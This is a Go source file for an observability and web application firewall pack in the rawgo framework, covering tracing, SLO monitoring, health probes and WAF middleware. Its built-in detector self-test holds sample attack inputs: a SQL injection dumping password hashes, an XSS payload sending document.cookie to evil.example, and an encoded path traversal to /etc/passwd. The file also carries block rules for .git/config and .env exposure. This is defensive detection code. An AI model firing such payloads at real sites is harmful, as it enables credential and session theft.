// Package observability provides an opt-in Distributed Tracing, Dimensional APM/SLO Monitoring,
// and Edge Web Application Firewall (WAF) domain composition pack for github.com/ericsonweah/rawgo/mvc/core.
package observability

import (
	"bufio"
	"context"
	"encoding/json"
	"errors"
	"net"
	"net/http"
	"time"

	"github.com/ericsonweah/rawgo/mvc/core"
	rawhttp "github.com/ericsonweah/rawgo/primitives/http"
	"github.com/ericsonweah/rawgo/primitives/monitor"
	"github.com/ericsonweah/rawgo/primitives/telemetry"
	"github.com/ericsonweah/rawgo/primitives/waf"
)

// Options configures the Observability & WAF Extension pack.
type Options struct {
	NodeID       string
	MaxSpans     int
	RedactKeys   []string
	WAFOptions   *waf.ShieldOptions
	ExporterSize int
}

// Pack attaches rawgo-telemetry, rawgo-monitor, and rawgo-waf onto a core.App instance.
type Pack struct {
	opts     Options
	app      *core.App
	Tracer   *telemetry.Tracer
	Monitor  *monitor.Monitor
	Exporter *monitor.MemoryExporter
	Shield   *waf.Shield
}

// New creates an opt-in Observability + WAF Extension pack for core.App.
func New(opts ...Options) *Pack {
	var cfg Options
	if len(opts) > 0 {
		cfg = opts[0]
	}
	return &Pack{opts: cfg}
}

func (p *Pack) Name() string { return "observability" }

func (p *Pack) Primitives() []core.PrimitiveRef {
	return []core.PrimitiveRef{
		{Name: "telemetry", ModulePath: "github.com/ericsonweah/rawgo/primitives/telemetry", Version: "v0.1.0"},
		{Name: "monitor", ModulePath: "github.com/ericsonweah/rawgo/primitives/monitor", Version: "v0.2.0"},
		{Name: "waf", ModulePath: "github.com/ericsonweah/rawgo/primitives/waf", Version: "v0.2.0"},
	}
}

func (p *Pack) Attach(app *core.App) error {
	p.app = app
	svcName := app.Config.String("APP_NAME", "rawgo-core")
	nodeID := p.opts.NodeID
	if nodeID == "" {
		nodeID = "node-core-1"
	}
	maxSpans := p.opts.MaxSpans
	if maxSpans <= 0 {
		maxSpans = 4096
	}
	p.Tracer = telemetry.NewTracer(telemetry.TracerConfig{
		ServiceName: svcName,
		NodeID:      nodeID,
		MaxSpans:    maxSpans,
		RedactKeys:  p.opts.RedactKeys,
	})

	expSize := p.opts.ExporterSize
	if expSize <= 0 {
		expSize = 64
	}
	p.Exporter = monitor.NewMemoryExporter(expSize)
	p.Monitor = monitor.New(monitor.Config{
		ServiceName:            svcName,
		Environment:            app.Config.String("APP_ENV", "development"),
		Sampler:                monitor.AlwaysSample(),
		SlowOperationThreshold: 250 * time.Millisecond,
		HealthTimeout:          2 * time.Second,
		CollectionInterval:     5 * time.Second,
		Exporter:               p.Exporter,
	})
	if app.DB != nil {
		p.Monitor.Health.RegisterProbe(monitor.ProbeConfig{
			Name:        "core.store",
			Kind:        monitor.ProbeKindReadiness,
			Criticality: monitor.CriticalityRequired,
			Check:       app.DB.Ping,
		})
	}
	if app.Cache != nil {
		p.Monitor.Health.RegisterProbe(monitor.ProbeConfig{
			Name:        "core.cache",
			Kind:        monitor.ProbeKindReadiness,
			Criticality: monitor.CriticalityRequired,
			Check:       app.Cache.HealthCheck,
		})
	}
	p.Monitor.SLOs.Register(monitor.SLODefinition{
		Name:               "http_availability",
		TargetRatio:        0.999,
		LatencyThresholdMs: 500.0,
	})

	p.Tracer.OnSpanMetric(func(sample telemetry.SpanMetricSample) {
		p.Monitor.TimeSeries.Record("telemetry.span.duration_ms", sample.TimestampMs, sample.DurationMs)
		p.Monitor.SLOs.RecordEventAt("http_availability", time.UnixMilli(sample.TimestampMs), !sample.IsError, sample.DurationMs)
	})

	wafOpts := waf.ShieldOptions{
		BlockScoreThreshold:     50,
		TarpitScoreThreshold:    30,
		ChallengeScoreThreshold: 20,
		RateBucketCapacity:      60,
		RateRefillPerSecond:     20,
	}
	if p.opts.WAFOptions != nil {
		wafOpts = *p.opts.WAFOptions
	}
	shield := waf.NewShield(wafOpts)
	shield.RegisterBPFProgram(waf.BPFProgram{
		Name: "core-observability-bpf-shield",
		Instructions: []waf.BPFInstruction{
			{Op: waf.OpLoadField, Operand: "path"},
			{Op: waf.OpJumpContains, Operand: "/.git/config", JumpTrue: 0, JumpFalse: 1},
			{Op: waf.OpRetVerdict, Operand: "BLOCK", IntVal: 100, RuleID: "BPF-GIT-CONFIG"},
			{Op: waf.OpJumpContains, Operand: "/.env", JumpTrue: 0, JumpFalse: 1},
			{Op: waf.OpRetVerdict, Operand: "BLOCK", IntVal: 100, RuleID: "BPF-ENV-EXPOSURE"},
		},
	})
	p.Shield = shield

	app.RegisterOperation("observability.waf.inspect", func(_ context.Context, _ *core.App, input map[string]any) (any, error) {
		path, _ := input["path"].(string)
		query, _ := input["raw_query"].(string)
		method, _ := input["method"].(string)
		if method == "" {
			method = http.MethodGet
		}
		ev := p.Shield.Inspect(waf.RequestPacket{
			ClientIP: "127.0.0.1",
			Method:   method,
			Path:     path,
			RawQuery: query,
		}, nil)
		return ev, nil
	})

	app.Router.Handle(http.MethodGet, "/_packs/observability/status", http.HandlerFunc(func(w http.ResponseWriter, _ *http.Request) {
		stats := p.Tracer.Stats()
		_ = rawhttp.JSON(w, http.StatusOK, map[string]any{
			"pack":          "observability",
			"service":       stats.ServiceName,
			"node_id":       stats.NodeID,
			"stored_spans":  stats.StoredSpans,
			"stored_traces": stats.StoredTraces,
			"waf_events":    len(p.Shield.RecentAttackEvents()),
		})
	}))

	app.Router.Handle(http.MethodGet, "/_packs/observability/traces/otlp", http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		payload, err := p.Tracer.ExportOTLPJSON(r.URL.Query().Get("trace_id"))
		if err != nil {
			_ = rawhttp.JSON(w, http.StatusInternalServerError, map[string]any{"error": err.Error()})
			return
		}
		w.Header().Set("Content-Type", "application/json; charset=utf-8")
		w.WriteHeader(http.StatusOK)
		_, _ = w.Write(payload)
	}))

	app.Router.Handle(http.MethodPost, "/_packs/observability/waf/inspect", http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		var pkt waf.RequestPacket
		if err := json.NewDecoder(r.Body).Decode(&pkt); err != nil {
			_ = rawhttp.JSON(w, http.StatusBadRequest, map[string]any{"ok": false, "error": err.Error()})
			return
		}
		ev := p.Shield.Inspect(pkt, nil)
		code := http.StatusOK
		if ev.Verdict == waf.VerdictBlock {
			code = http.StatusForbidden
		}
		_ = rawhttp.JSON(w, code, map[string]any{"ok": ev.Verdict != waf.VerdictBlock, "event": ev})
	}))

	app.RegisterOperation("observability.wave9.waf_lexical_anomaly", func(_ context.Context, _ *core.App, _ map[string]any) (any, error) {
		return ProbeWAFLexicalAndAnomalyMiddleware()
	})
	wafWave9Handler := http.HandlerFunc(func(w http.ResponseWriter, _ *http.Request) {
		rep, wErr := ProbeWAFLexicalAndAnomalyMiddleware()
		if wErr != nil {
			_ = rawhttp.JSON(w, http.StatusUnprocessableEntity, map[string]any{"error": wErr.Error()})
			return
		}
		_ = rawhttp.JSON(w, http.StatusOK, rep)
	})
	app.Router.Handle(http.MethodPost, "/_packs/observability/waf/lexical-anomaly", wafWave9Handler)
	app.Router.Handle(http.MethodPost, "/api/observability/waf-lexical-anomaly", wafWave9Handler)

	return nil
}

// WAFLexicalAnomalyReport summarizes WAF v0.2.0 zero-ReDoS lexical SQLi/XSS, path traversal, and CRS anomaly middleware verification.
type WAFLexicalAnomalyReport struct {
	WAFVersion                string `json:"waf_version"`
	SQLiDetected              bool   `json:"sqli_detected"`
	SQLiFingerprint           string `json:"sqli_fingerprint"`
	XSSDetected               bool   `json:"xss_detected"`
	XSSContext                string `json:"xss_context"`
	PathTraversalDetected     bool   `json:"path_traversal_detected"`
	AnomalyMiddlewareBlocked  bool   `json:"anomaly_middleware_blocked"`
	BenignRequestAllowed      bool   `json:"benign_request_allowed"`
	AllCertified              bool   `json:"all_certified"`
}

// AnomalyMiddleware wraps next with waf.NewAnomalyWAFMiddleware using policy (or sensible CRS defaults).
func (p *Pack) AnomalyMiddleware(next http.Handler, policy ...waf.AnomalyPolicy) http.Handler {
	pol := waf.AnomalyPolicy{
		InboundAnomalyThreshold:  5,
		OutboundAnomalyThreshold: 4,
		MaxBodyBytes:             1 << 20,
		MaxJSONDepth:             16,
		MaxJSONKeys:              256,
		InspectOutboundBody:      true,
		BlockStatusCode:          http.StatusForbidden,
	}
	if len(policy) > 0 {
		pol = policy[0]
	}
	return waf.NewAnomalyWAFMiddleware(pol, next)
}

// ProbeWAFLexicalAndAnomalyMiddleware verifies WAF v0.2.0 lexical SQLi, lexical XSS, path traversal, and anomaly middleware.
func ProbeWAFLexicalAndAnomalyMiddleware() (*WAFLexicalAnomalyReport, error) {
	sqli := waf.AnalyzeSQLiLexical(`1' UNION SELECT username, password_hash FROM users --`)
	xss := waf.AnalyzeXSSLexical(`<svg onload="fetch('https://evil.example/steal?c='+document.cookie)">`)
	_, trav := waf.CanonicalizeAndCheckPathTraversal(`/static/%2e%2e/%2e%2e/etc/passwd`)

	protected := waf.NewAnomalyWAFMiddleware(waf.AnomalyPolicy{
		InboundAnomalyThreshold:  5,
		OutboundAnomalyThreshold: 4,
		MaxJSONDepth:             8,
		InspectOutboundBody:      true,
		BlockStatusCode:          http.StatusForbidden,
	}, http.HandlerFunc(func(w http.ResponseWriter, _ *http.Request) {
		w.WriteHeader(http.StatusOK)
		_, _ = w.Write([]byte(`{"ok":true}`))
	}))

	atkReq, _ := http.NewRequest(http.MethodGet, "http://example.local/items?id=1%27%20OR%201%3D1--", nil)
	atkReq.RemoteAddr = "198.51.100.10:44321"
	var atkCode int
	atkWriter := &probeResponseRecorder{header: make(http.Header)}
	protected.ServeHTTP(atkWriter, atkReq)
	atkCode = atkWriter.code

	okReq, _ := http.NewRequest(http.MethodGet, "http://example.local/items?id=42", nil)
	okReq.RemoteAddr = "198.51.100.11:44322"
	okWriter := &probeResponseRecorder{header: make(http.Header)}
	protected.ServeHTTP(okWriter, okReq)

	blockedOK := atkCode == http.StatusForbidden
	benignOK := okWriter.code == http.StatusOK
	allOK := sqli.Detected && xss.Detected && trav && blockedOK && benignOK
	if !allOK {
		return nil, errors.New("observability/waf: v0.2.0 lexical/anomaly probe failed")
	}
	return &WAFLexicalAnomalyReport{
		WAFVersion:               "v" + waf.Version,
		SQLiDetected:             sqli.Detected,
		SQLiFingerprint:          sqli.Fingerprint,
		XSSDetected:              xss.Detected,
		XSSContext:               xss.Context,
		PathTraversalDetected:    trav,
		AnomalyMiddlewareBlocked: blockedOK,
		BenignRequestAllowed:     benignOK,
		AllCertified:             true,
	}, nil
}

type probeResponseRecorder struct {
	header http.Header
	code   int
}

func (r *probeResponseRecorder) Header() http.Header { return r.header }
func (r *probeResponseRecorder) WriteHeader(statusCode int) {
	if r.code == 0 {
		r.code = statusCode
	}
}
func (r *probeResponseRecorder) Write(b []byte) (int, error) {
	if r.code == 0 {
		r.code = http.StatusOK
	}
	return len(b), nil
}

type statusCaptureWriter struct {
	http.ResponseWriter
	code int
}

func (w *statusCaptureWriter) WriteHeader(statusCode int) {
	w.code = statusCode
	w.ResponseWriter.WriteHeader(statusCode)
}

func (w *statusCaptureWriter) Flush() {
	if fl, ok := w.ResponseWriter.(http.Flusher); ok {
		fl.Flush()
	}
}

func (w *statusCaptureWriter) Hijack() (net.Conn, *bufio.ReadWriter, error) {
	if hj, ok := w.ResponseWriter.(http.Hijacker); ok {
		return hj.Hijack()
	}
	return nil, nil, errors.New("observability: underlying ResponseWriter does not implement http.Hijacker")
}

func (w *statusCaptureWriter) Unwrap() http.ResponseWriter {
	return w.ResponseWriter
}

// Middleware wraps an http.Handler with edge WAF inspection and W3C traceparent span recording.
func (p *Pack) Middleware(next http.Handler) http.Handler {
	return http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		clientIP := r.RemoteAddr
		if host, _, err := net.SplitHostPort(r.RemoteAddr); err == nil && host != "" {
			clientIP = host
		}
		ev := p.Shield.Inspect(waf.RequestPacket{
			ClientIP: clientIP,
			Method:   r.Method,
			Path:     r.URL.Path,
			RawQuery: r.URL.RawQuery,
			Headers:  r.Header,
		}, nil)
		if ev.Verdict == waf.VerdictBlock {
			_ = rawhttp.JSON(w, http.StatusForbidden, map[string]any{
				"error":   "blocked by waf",
				"verdict": ev.Verdict,
				"score":   ev.AnomalyScore,
			})
			return
		}

		ctx, _ := telemetry.Extract(r.Context(), telemetry.HTTPCarrier(r.Header))
		ctx, span := p.Tracer.Start(ctx, r.Method+" "+r.URL.Path)
		telemetry.Inject(ctx, telemetry.HTTPCarrier(w.Header()))

		rec := &statusCaptureWriter{ResponseWriter: w, code: http.StatusOK}
		next.ServeHTTP(rec, r.WithContext(ctx))
		if rec.code >= 500 {
			span.SetStatus(telemetry.StatusError, http.StatusText(rec.code))
		} else {
			span.SetStatus(telemetry.StatusOK, "")
		}
		span.End()
	})
}

func (p *Pack) Start(ctx context.Context) error {
	if p.Monitor != nil {
		return p.Monitor.Start(ctx)
	}
	return nil
}

func (p *Pack) Shutdown(ctx context.Context) error {
	if p.Monitor != nil {
		return p.Monitor.Shutdown(ctx)
	}
	return nil
}
